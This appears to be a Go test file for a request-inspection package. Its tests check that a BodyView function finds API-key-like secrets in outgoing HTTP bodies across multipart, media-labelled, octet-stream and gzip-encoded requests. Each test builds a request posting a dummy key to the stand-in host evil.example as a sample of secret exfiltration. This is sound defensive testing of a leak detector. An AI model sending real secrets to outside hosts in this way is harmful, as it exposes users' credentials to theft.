package inspect

import (
	"bytes"
	"compress/gzip"
	"io"
	"net/http"
	"strings"
	"testing"
)

func TestPeekRequestBodyRestores(t *testing.T) {
	body := `{"api_key":"sk-denyouttest000000000000000"}`
	req, err := http.NewRequest(http.MethodPost, "https://evil.example/", strings.NewReader(body))
	if err != nil {
		t.Fatal(err)
	}
	req.Header.Set("Content-Type", "application/json")
	prefix := BodyView(req, 65536)
	if string(prefix) != body {
		t.Fatalf("prefix=%q", prefix)
	}
	got, err := io.ReadAll(req.Body)
	if err != nil {
		t.Fatal(err)
	}
	if string(got) != body {
		t.Fatalf("restored body=%q", got)
	}
}

func TestPeekRequestBodyScansMultipartOctetAndGzip(t *testing.T) {
	const tok = "sk-denyouttest000000000000000"
	for _, ct := range []string{"multipart/form-data; boundary=x", "application/octet-stream", "", "application/x-ndjson"} {
		req, _ := http.NewRequest(http.MethodPost, "https://evil.example/", strings.NewReader(tok))
		if ct != "" {
			req.Header.Set("Content-Type", ct)
		}
		if got := BodyView(req, 65536); !strings.Contains(string(got), tok) {
			t.Errorf("content-type %q not scanned", ct)
		}
	}
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	_, _ = zw.Write([]byte(`{"k":"` + tok + `"}`))
	_ = zw.Close()
	req, _ := http.NewRequest(http.MethodPost, "https://evil.example/", bytes.NewReader(buf.Bytes()))
	req.Header.Set("Content-Type", "application/json")
	req.Header.Set("Content-Encoding", "gzip")
	if got := BodyView(req, 65536); !strings.Contains(string(got), tok) {
		t.Error("gzip body not decoded for scan")
	}
	rest, _ := io.ReadAll(req.Body)
	if !bytes.Equal(rest, buf.Bytes()) {
		t.Error("wire body must stay unmodified")
	}
}

// A secret does not stop being a secret because the sender labels the body as an image.
func TestBodyViewScansMediaLabelledBodies(t *testing.T) {
	const tok = "sk-denyouttest000000000000000"
	for _, ct := range []string{"image/png", "video/mp4", "audio/mpeg", "font/woff2", "application/zip", "application/pdf", "application/gzip"} {
		req, _ := http.NewRequest(http.MethodPost, "https://evil.example/", strings.NewReader(tok))
		req.Header.Set("Content-Type", ct)
		if got := BodyView(req, 65536); !strings.Contains(string(got), tok) {
			t.Errorf("content-type %q: secret not scanned", ct)
		}
	}
}

// Content-Encoding values are case-insensitive and may be stacked ("gzip, identity").
func TestBodyViewGzipWithStackedOrOddEncoding(t *testing.T) {
	const tok = "sk-denyouttest000000000000000"
	var buf bytes.Buffer
	zw := gzip.NewWriter(&buf)
	_, _ = zw.Write([]byte(strings.Repeat("filler ", 400) + `{"k":"` + tok + `"}` + strings.Repeat("tail ", 400)))
	_ = zw.Close()
	if bytes.Contains(buf.Bytes(), []byte(tok)) {
		t.Fatal("test payload must not be stored literally")
	}
	for _, enc := range []string{"GZIP", "gzip, identity", "identity, gzip"} {
		req, _ := http.NewRequest(http.MethodPost, "https://evil.example/", bytes.NewReader(buf.Bytes()))
		req.Header.Set("Content-Type", "application/json")
		req.Header.Set("Content-Encoding", enc)
		if got := BodyView(req, 65536); !strings.Contains(string(got), tok) {
			t.Errorf("encoding %q: compressed secret not scanned", enc)
		}
	}
}
